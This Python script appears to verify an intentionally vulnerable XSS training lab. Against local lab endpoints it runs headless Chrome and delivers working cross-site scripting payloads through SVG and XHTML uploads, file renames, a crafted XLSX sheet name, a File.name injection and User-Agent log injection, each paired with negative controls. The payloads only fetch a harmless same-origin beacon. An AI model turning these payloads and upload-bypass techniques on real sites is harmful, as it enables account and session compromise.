#!/usr/bin/env python3
"""Independent browser/beacon verifier for the workflow and browser-local cases.

Uses only harmless beacon fetches. Every repetition resets lab state, clears the
beacon log, and calibrates the oracle with a known positive basic-level1 probe.
"""
import argparse,base64,html,json,os,re,shutil,subprocess,tempfile,time,urllib.parse,zipfile
from pathlib import Path
import requests

CHROME=os.environ.get('CHROME','google-chrome')

def chrome(url,timeout=15):
    prof=tempfile.mkdtemp(prefix='xsscase-chrome-')
    try:
        p=subprocess.run([CHROME,'--headless=new','--disable-gpu','--no-sandbox','--no-first-run',f'--user-data-dir={prof}','--dump-dom',url],capture_output=True,text=True,timeout=timeout)
        return {'rc':p.returncode,'dom':p.stdout[-5000:],'stderr':p.stderr[-1500:]}
    except subprocess.TimeoutExpired as e:
        return {'rc':124,'dom':(e.stdout or '')[-5000:] if isinstance(e.stdout,str) else '', 'stderr':'timeout'}
    finally: shutil.rmtree(prof,ignore_errors=True)

def beacon(base,token):
    return requests.get(base+'/beacon/log',params={'token':token},timeout=5).json()

def hit(base,url,token):
    c=chrome(url); b=beacon(base,token)
    return c,b

def xlsx_bytes(payload):
    # XLSX is a ZIP; the sheet name must be XML-escaped in the container and is decoded by the parser.
    esc=html.escape(payload,quote=True)
    workbook=f'''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheets><sheet name="{esc}" sheetId="1" r:id="rId1"/><sheet name="normal" sheetId="2" r:id="rId2"/></sheets></workbook>'''
    path=Path(tempfile.mkdtemp(prefix='xsscase-fixture-'))/'payload.xlsx'
    with zipfile.ZipFile(path,'w') as z:
        z.writestr('[Content_Types].xml','<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"></Types>')
        z.writestr('xl/workbook.xml',workbook)
    data=path.read_bytes(); shutil.rmtree(path.parent,ignore_errors=True)
    return data

def encode_script(js):
    return '<script>'+js+'</script>'

def filedom_bootstrap_url(base,level,filename):
    fn=json.dumps(filename)
    js=f"""const name={fn};const frame=document.createElement('iframe');frame.src='/filedom/level{level}/';frame.onload=()=>{{const w=frame.contentWindow;const f=new w.File(['x'],name,{{type:'text/plain'}});const dt=new w.DataTransfer();dt.items.add(f);const inp=frame.contentDocument.querySelector('input[type=file]');inp.files=dt.files;inp.dispatchEvent(new w.Event('change',{{bubbles:true}}));}};document.documentElement.appendChild(frame);"""
    return base+'/basic/level1/?query='+urllib.parse.quote(encode_script(js),safe='')

def bootstrap_url(base,level,data):
    b64=base64.b64encode(data).decode()
    js=f"""const b64='{b64}';const bin=Uint8Array.from(atob(b64),c=>c.charCodeAt(0));const f=new File([bin],'workbook.xlsx',{{type:'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet'}});const dt=new DataTransfer();dt.items.add(f);const form=document.createElement('form');form.method='POST';form.action='/docrender/level{level}/';form.enctype='multipart/form-data';const inp=document.createElement('input');inp.type='file';inp.name='file';inp.files=dt.files;form.appendChild(inp);document.documentElement.appendChild(form);form.submit();"""
    return base+'/basic/level1/?query='+urllib.parse.quote(encode_script(js),safe='')

def upload(base,level,filename,content,ctype='application/octet-stream'):
    r=requests.post(base+f'/filevault/level{level}/',files={'file':(filename,content,ctype)},timeout=10)
    m=re.search(r"href='([^']+)'",r.text)
    return r,(base+m.group(1)) if m else None

def reset(base):
    requests.post(base+'/reset',timeout=5)
    requests.post(base+'/beacon/log/clear',timeout=5)

def run_rep(base,rep,outdir):
    reset(base)
    caltoken=f'cal-r{rep}'
    calpayload=f"<img src=x onerror=\"fetch('/beacon/{caltoken}')\">"
    calurl=base+'/basic/level1/?query='+urllib.parse.quote(calpayload,safe='')
    c,b=hit(base,calurl,caltoken)
    if not b.get('fired'): raise RuntimeError('oracle positive calibration failed')
    rows=[]
    def rec(case,expected,observed,evidence):
        rows.append({'case_id':case,'repetition':rep,'expected':expected,'observed':observed,'pass':expected==observed,'evidence':evidence,'ts':time.strftime('%Y-%m-%dT%H:%M:%SZ',time.gmtime())})
    # filevault 1: active SVG artifact
    token=f'fv1-r{rep}'; payload=f'<svg xmlns="http://www.w3.org/2000/svg" onload="fetch(\'/beacon/{token}\')"></svg>'
    r,art=upload(base,1,'payload.svg',payload,'image/svg+xml'); c,b=hit(base,art,token)
    rec('case-filevault-svg-artifact',True,bool(b.get('fired')),{'artifact':art,'beacon':b,'chrome_rc':c['rc'],'referers':b.get('referers')})
    # filevault 2: xhtml extension bypass
    token=f'fv2-r{rep}'; payload=f'<html xmlns="http://www.w3.org/1999/xhtml"><head><script>fetch(\'/beacon/{token}\')</script></head><body></body></html>'
    r,art=upload(base,2,'payload.xht',payload,'application/xhtml+xml'); c,b=hit(base,art,token)
    rec('case-filevault-xhtml-extension-bypass',True,bool(b.get('fired')),{'artifact':art,'beacon':b,'chrome_rc':c['rc'],'referers':b.get('referers')})
    # filevault 3: upload then rename, stored listing render
    token=f'fv3-r{rep}'
    r,art=upload(base,3,'benign.txt','benign','text/plain')
    m=re.search(r"name='token' value='([^']+)'",r.text); upToken=m.group(1) if m else ''
    payload=f'<img src=x onerror="fetch(\'/beacon/{token}\')">.txt'
    rr=requests.post(base+'/filevault/level3/rename',data={'token':upToken,'new_name':payload},timeout=10)
    c,b=hit(base,base+'/filevault/level3/',token)
    rec('case-filevault-rename-listing',True,bool(b.get('fired')),{'upload_token':upToken,'rename_status':rr.status_code,'beacon':b,'chrome_rc':c['rc'],'referers':b.get('referers')})
    # filevault 4 negative control: same active bytes but attachment/plain
    token=f'fv4-r{rep}'; payload=f'<svg xmlns="http://www.w3.org/2000/svg" onload="fetch(\'/beacon/{token}\')"></svg>'
    r,art=upload(base,4,'payload.svg',payload,'image/svg+xml'); c,b=hit(base,art,token)
    rec('case-filevault-attachment-control',False,bool(b.get('fired')),{'artifact':art,'beacon':b,'chrome_rc':c['rc'],'referers':b.get('referers')})
    # docrender positive and escaped control through real browser multipart submission
    for level,case,expect in ((1,'case-docrender-xlsx-sheet-nav',True),(2,'case-docrender-xlsx-escaped-control',False)):
        token=f'dr{level}-r{rep}'; payload=f'<img src=x onerror="fetch(\'/beacon/{token}\')">'
        data=xlsx_bytes(payload); url=bootstrap_url(base,level,data)
        c,b=hit(base,url,token)
        rec(case,expect,bool(b.get('fired')),{'bootstrap':'basic-level1 browser multipart submit','beacon':b,'chrome_rc':c['rc'],'referers':b.get('referers'),'final_dom_tail':c['dom'][-400:]})
    # filedom positive and textContent control: a same-origin automation iframe
    # assigns a synthesized File object to the real file input. The exploit bytes
    # are the File.name; the filename deliberately contains no slash, so the
    # beacon path is assembled with String.fromCharCode(47).
    for level,case,expect in ((1,'case-filedom-name-innerhtml',True),(2,'case-filedom-name-text-control',False)):
        token=f'fd{level}-r{rep}'
        filename=f'<img src=x onerror="fetch(location.origin+String.fromCharCode(47)+\'beacon\'+String.fromCharCode(47)+\'{token}\')">'
        url=filedom_bootstrap_url(base,level,filename)
        c,b=hit(base,url,token)
        rec(case,expect,bool(b.get('fired')),{'bootstrap':'basic-level1 same-origin iframe file-input assignment','filename':filename,'beacon':b,'chrome_rc':c['rc'],'referers':b.get('referers')})
    # logviewer positive and escaped control: collect attacker-controlled User-Agent,
    # then independently navigate the viewer in headless Chrome.
    for level,case,expect in ((1,'case-logviewer-useragent-logview',True),(2,'case-logviewer-escaped-control',False)):
        token=f'lv{level}-r{rep}'
        payload=f"<img src=x onerror=\"fetch('/beacon/{token}')\">"
        cr=requests.get(base+f'/logviewer/level{level}/collect',headers={'User-Agent':payload},timeout=10)
        c,b=hit(base,base+f'/logviewer/level{level}/',token)
        rec(case,expect,bool(b.get('fired')),{'collect_status':cr.status_code,'beacon':b,'chrome_rc':c['rc'],'referers':b.get('referers'),'viewer_tail':c['dom'][-400:]})
    return rows

def main():
    ap=argparse.ArgumentParser(); ap.add_argument('--base',default='http://127.0.0.1:3000'); ap.add_argument('--out',default='docs/xss/verification'); ap.add_argument('--repetitions',type=int,default=2)
    a=ap.parse_args(); out=Path(a.out); out.mkdir(parents=True,exist_ok=True)
    runid=time.strftime('%Y%m%dT%H%M%SZ',time.gmtime()); rows=[]
    for rep in range(1,a.repetitions+1): rows.extend(run_rep(a.base,rep,out))
    result_path=out/'results.jsonl'
    with result_path.open('a') as f:
        for r in rows: f.write(json.dumps(r,ensure_ascii=False)+'\n')
    summary={'run_id':runid,'base':a.base,'total':len(rows),'pass':sum(r['pass'] for r in rows),'fail':sum(not r['pass'] for r in rows),'cases':sorted(set(r['case_id'] for r in rows)),'results_file':str(result_path)}
    (out/'latest-summary.json').write_text(json.dumps(summary,indent=1)+'\n')
    print(json.dumps(summary,indent=1))
    if summary['fail']: raise SystemExit(1)
if __name__=='__main__': main()
